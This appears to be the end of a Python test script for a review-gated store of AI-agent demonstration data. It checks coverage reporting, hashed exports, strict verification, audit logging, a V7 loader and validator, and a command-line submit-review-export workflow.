    check("coverage counts no_tool", coverage["behaviors"]["no_tool"]["accepted"] >= 1)
    check("coverage counts terminal ask_user",
          coverage["behaviors"]["terminal_ask_user"]["accepted"] >= 1)
    check("pilot is not complete", coverage["pilot_complete"] is False)
    check("missing pilot behaviours listed",
          "fs_delete" in coverage["missing_pilot_behaviors"])
    check("coverage never claims the V7 gate",
          coverage["v7_full_gate"] == "not_evaluated_here")
    check("V7 controlled floors not satisfied by the pilot",
          coverage["v7_controlled_floors_satisfied"] is False)

    manifest = store.export(at="2026-11-26T12:00:00+00:00")
    check("manifest lists four demos", manifest["accepted_demos"] == 4)
    for name, info in manifest["files"].items():
        path = os.path.join(store.export_dir, name)
        check(f"export file hashed: {name}", os.path.isfile(path)
              and C._file_sha256(path) == info["sha256"])
    check("export excludes non-accepted content",
          manifest["note"].startswith("Only accepted demonstrations"))
    report = store.verify(strict=True)
    check("store verifies strictly after export", report["ok"], str(report["errors"]))
    check("export audit event written",
          any(e["event"] == "export" for e in store.audit_entries()))

    loaded = V7.load_controlled_v7(store.export_dir, BENCH)
    check("V7 loader accepts the export", len(loaded["records"]) == 4)
    check("V7 loader sees two reviewers",
          loaded["reviewers"] == ["bob", "carol"], str(loaded["reviewers"]))
    check("V7 loader sees the behaviours",
          {"fs_move", "no_tool", "terminal_ask_user", "manual_recovery"} <=
          set(loaded["behaviors"]), str(loaded["behaviors"]))

    proc = subprocess.run(
        [sys.executable, os.path.join(ROOT, "tools", "validate_controlled_v7.py"),
         "--dir", store.export_dir, "--bench-dir", BENCH],
        cwd=ROOT, capture_output=True, text=True)
    check("independent validator accepts the export", proc.returncode == 0,
          proc.stdout + proc.stderr)


def test_cli():
    print("\n[cli]")
    root = os.path.join(TMP, "cli")
    if os.path.isdir(root):
        shutil.rmtree(root)

    def run(*args):
        proc = subprocess.run([sys.executable, TOOLS, "--root", root, *args],
                              cwd=ROOT, capture_output=True, text=True)
        return proc

    proc = run("init")
    check("cli init succeeds", proc.returncode == 0, proc.stderr)
    store = C.ControlledStore(root, bench_dir=BENCH)
    specs = fixtures(store)

    spec_path = os.path.join(TMP, "cli-spec.json")
    with open(spec_path, "w", encoding="utf-8") as fh:
        json.dump(specs["notool"]["spec"], fh)
    proc = run("scenario-add", "--file", spec_path)
    check("cli scenario-add succeeds", proc.returncode == 0, proc.stderr)

    demo = demo_notool(store, specs)
    demo_path = os.path.join(TMP, "cli-demo.json")
    with open(demo_path, "w", encoding="utf-8") as fh:
        json.dump(demo, fh)
    proc = run("submit", "--file", demo_path, "--actor", "alice")
    check("cli submit succeeds", proc.returncode == 0, proc.stderr)
    sub = json.loads(proc.stdout)
    check("cli submit returns hash", len(sub["content_sha256"]) == 64)

    template_path = os.path.join(TMP, "cli-review.json")
    proc = run("review-template", "--demo-id", "d-notool",
               "--content-sha", sub["content_sha256"], "--review-id", "r-cli-bob",
               "--reviewer-id", "bob", "--reviewer-identity", "Bob Reviewer",
               "--out", template_path)
    check("cli review-template succeeds", proc.returncode == 0, proc.stderr)
    with open(template_path, encoding="utf-8") as fh:
        template = json.load(fh)
    check("template is bound to the content hash",
          template["content_sha256"] == sub["content_sha256"])
    check("template checklist starts false",
          not any(template["checklist"].values()))

    proc = run("review", "--file", template_path)
    check("incomplete review rejected", proc.returncode == 2, proc.stdout)
    check("incomplete review explains why",
          "checklist_missing" in proc.stdout, proc.stdout)

    proc = run("status")
    check("cli status succeeds", proc.returncode == 0, proc.stderr)
    check("cli status shows submitted",
          json.loads(proc.stdout)["demos"][0]["state"] == "submitted")

    proc = run("coverage")
    check("cli coverage succeeds", proc.returncode == 0, proc.stderr)
    check("cli coverage has zero accepted", json.loads(proc.stdout)["accepted_demos"] == 0)

    proc = run("verify")
    check("cli verify succeeds before export", proc.returncode == 0, proc.stdout)
    proc = run("verify", "--strict")
    check("cli strict verify requires export", proc.returncode == 1, proc.stdout)
    proc = run("export")
    check("cli export succeeds", proc.returncode == 0, proc.stderr)
    proc = run("verify", "--strict")
    check("cli strict verify succeeds after export", proc.returncode == 0, proc.stdout)
    proc = run("audit", "--verify")
    check("cli audit verifies", proc.returncode == 0, proc.stdout)


def main():
    os.makedirs(TMP, exist_ok=True)
    for test in (
        test_init,
        test_scenario_gate,
        test_demo_gate,
        test_behavior_gates,
        test_safety_scan,
        test_two_review_workflow,
        test_revisions_and_immutability,
        test_rejection_preserved,
        test_missing_scenario_detected,
        test_audit_tamper,
        test_duplicates,
        test_family_split,
        test_coverage_and_export,
        test_cli,
    ):
        test()
    print(f"\n{'PASS' if not FAILS else 'FAIL'}: {len(FAILS)} failure(s)")
    if FAILS:
        for name in FAILS:
            print("  - " + name)
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
